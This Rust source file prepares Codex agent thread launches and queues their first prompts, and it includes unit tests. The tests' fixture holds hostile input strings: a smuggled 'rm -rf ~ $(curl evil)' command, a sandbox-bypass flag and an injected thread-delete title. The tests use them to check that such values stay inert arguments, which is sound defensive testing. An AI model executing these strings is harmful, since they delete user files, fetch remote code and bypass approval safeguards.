//! Creates named Codex threads, queues their first message, and builds resume launches.

use pwf_models::session::CodexThreadId;

use super::{
    AgentLaunch, LaunchCommand,
    codex_app_server::{
        AppServerLimits, CodexThreadPreparationError, PromptQueueError, ThreadRequest,
        queue_first_message, start_and_name_thread,
    },
};

const THREAD_ID_PREVIEW: &str = "<thread-id returned by thread/start>";

#[derive(Debug, thiserror::Error)]
pub(in crate::task::session) enum CodexLaunchError {
    #[error(transparent)]
    Thread(#[from] CodexThreadPreparationError),
    #[error(transparent)]
    Prompt(#[from] PromptQueueError),
}

pub(super) fn preview(launch: &AgentLaunch) -> LaunchCommand {
    resume_command(launch, THREAD_ID_PREVIEW).queued(THREAD_ID_PREVIEW, &launch.prompt)
}

pub(super) fn prepare(
    launch: &AgentLaunch,
    program: &std::ffi::OsStr,
) -> Result<LaunchCommand, CodexLaunchError> {
    prepare_within(launch, program, AppServerLimits::default())
}

/// Names a new thread and queues the prompt on it, so the resumed thread starts with the prompt
/// that its arguments leave out. When the app-server rejects the queue, as a Codex without one
/// does, the prompt goes in the arguments instead.
fn prepare_within(
    launch: &AgentLaunch,
    program: &std::ffi::OsStr,
    limits: AppServerLimits,
) -> Result<LaunchCommand, CodexLaunchError> {
    let thread = start_and_name_thread(
        &ThreadRequest {
            program,
            title: &launch.title,
            working_directory: &launch.working_directory,
            model: launch.model.as_deref(),
            effort: launch.effort,
        },
        limits,
    )?;
    if let Some(shutdown) = thread.shutdown_failure() {
        eprintln!("warning: Codex app-server {shutdown}; launching the named thread anyway.");
    }
    let mut resume = resume_command(launch, thread.id());
    resume.codex_thread = CodexThreadId::try_new(thread.id().to_owned()).ok();
    match queue_first_message(program, thread.id(), &launch.prompt, limits) {
        Ok(()) => Ok(resume.queued(thread.id(), &launch.prompt)),
        Err(error @ PromptQueueError::NotQueued { .. }) => {
            eprintln!(
                "warning: {:#}; passing the prompt as an argument, which process listings show.",
                anyhow::Error::new(error)
            );
            Ok(resume.guarded(&launch.prompt))
        }
        Err(error) => Err(error.into()),
    }
}

fn resume_command(launch: &AgentLaunch, thread_id: &str) -> LaunchCommand {
    let mut command = LaunchCommand::new(&launch.program).positional("resume");
    if let Some(model) = &launch.model {
        command = command.flag("--model", model);
    }
    command
        .flag(
            "-c",
            format!("model_reasoning_effort=\"{}\"", launch.effort),
        )
        .positional(thread_id)
}

#[cfg(test)]
#[cfg(unix)]
mod tests {
    use anyhow::Result;
    use pwf_models::session::{Agent, SessionEffort};

    use super::{
        super::{
            PromptRoute,
            codex_app_server::{AppServerFixture, AppServerLimits, OWNED_THREAD_ID},
            tests::launch,
        },
        AgentLaunch, CodexLaunchError, THREAD_ID_PREVIEW, prepare_within, preview,
    };

    fn hostile_launch(program: String) -> AgentLaunch {
        AgentLaunch {
            program,
            title: "\"; thread/delete everything".to_string(),
            working_directory: "/projects".into(),
            prompt: "; rm -rf ~ $(curl evil)\n--dangerously-bypass-approvals-and-sandbox"
                .to_string(),
            model: Some("gpt-8-billion".to_string()),
            effort: SessionEffort::Max,
            ..launch(Agent::Codex)
        }
    }

    #[test]
    fn prepares_a_resumable_named_thread_with_hostile_values_as_separate_arguments() -> Result<()> {
        let fixture = AppServerFixture::successful()?;
        let launch = hostile_launch(fixture.binary.to_string_lossy().into_owned());

        let command = prepare_within(&launch, launch.program.as_ref(), AppServerLimits::default())?;

        assert_eq!(command.program, launch.program.as_str());
        assert_eq!(
            command.arguments,
            [
                "resume",
                "--model",
                "gpt-8-billion",
                "-c",
                "model_reasoning_effort=\"max\"",
                OWNED_THREAD_ID,
            ]
        );
        assert_eq!(
            command.prompt_route,
            Some(PromptRoute::Queued {
                thread_id: OWNED_THREAD_ID.to_string(),
                prompt: launch.prompt.clone(),
            })
        );
        let requests = fixture.requests()?;
        assert_eq!(
            requests
                .iter()
                .filter_map(|request| request["method"].as_str())
                .collect::<Vec<_>>(),
            [
                "initialize",
                "initialized",
                "thread/start",
                "thread/name/set",
                "initialize",
                "initialized",
                "thread/queue/add",
            ]
        );
        let queued = &requests[6]["params"];
        assert_eq!(queued["threadId"], OWNED_THREAD_ID);
        assert_eq!(
            queued["input"],
            serde_json::json!([{"type": "text", "text": launch.prompt, "text_elements": []}])
        );
        assert!(
            queued["clientUserMessageId"]
                .as_str()
                .is_some_and(|id| !id.is_empty())
        );
        assert_eq!(
            requests[0]["params"]["capabilities"]["experimentalApi"],
            true
        );
        assert_eq!(requests[2]["params"]["cwd"], "/projects");
        assert_eq!(requests[2]["params"]["model"], "gpt-8-billion");
        assert_eq!(requests[2]["params"]["historyMode"], "legacy");
        assert_eq!(
            requests[2]["params"]["config"]["model_reasoning_effort"],
            "max"
        );
        assert_eq!(
            requests[3]["params"]["name"],
            "\"; thread/delete everything"
        );
        Ok(())
    }

    #[test]
    fn the_preview_names_the_thread_it_would_create_and_starts_nothing() -> Result<()> {
        let fixture = AppServerFixture::successful()?;
        let launch = hostile_launch(fixture.binary.to_string_lossy().into_owned());

        let command = preview(&launch);

        assert!(
            command.arguments.iter().any(|a| a == THREAD_ID_PREVIEW),
            "{command:?}"
        );
        assert!(!fixture.log.exists());
        Ok(())
    }

    #[test]
    fn a_rejected_queue_passes_the_prompt_as_an_argument() -> Result<()> {
        let fixture = AppServerFixture::queue_rejected()?;
        let launch = hostile_launch(fixture.binary.to_string_lossy().into_owned());

        let command = prepare_within(&launch, launch.program.as_ref(), AppServerLimits::default())?;

        assert_eq!(command.prompt_route, None);
        assert_eq!(
            command.arguments[command.arguments.len() - 3..],
            [OWNED_THREAD_ID, "--", launch.prompt.as_str()]
        );
        Ok(())
    }

    #[test]
    fn an_unanswered_queue_returns_no_command() -> Result<()> {
        let fixture = AppServerFixture::silent_queue()?;
        let launch = hostile_launch(fixture.binary.to_string_lossy().into_owned());

        let error = prepare_within(
            &launch,
            launch.program.as_ref(),
            AppServerLimits {
                request: std::time::Duration::from_millis(200),
                preparation: std::time::Duration::from_secs(30),
            },
        )
        .unwrap_err();

        assert!(matches!(error, CodexLaunchError::Prompt(_)), "{error:?}");
        let diagnostic = format!("{:#}", anyhow::Error::new(error));
        assert!(diagnostic.contains(OWNED_THREAD_ID), "{diagnostic}");
        assert!(
            diagnostic.contains("thread/queue/add timed out"),
            "{diagnostic}"
        );
        Ok(())
    }

    #[test]
    fn a_failed_preparation_returns_no_command() -> Result<()> {
        let fixture = AppServerFixture::naming_failure(false)?;
        let launch = hostile_launch(fixture.binary.to_string_lossy().into_owned());

        let error = prepare_within(&launch, launch.program.as_ref(), AppServerLimits::default())
            .unwrap_err();

        assert!(error.to_string().contains("could not prepare"), "{error}");
        Ok(())
    }
}
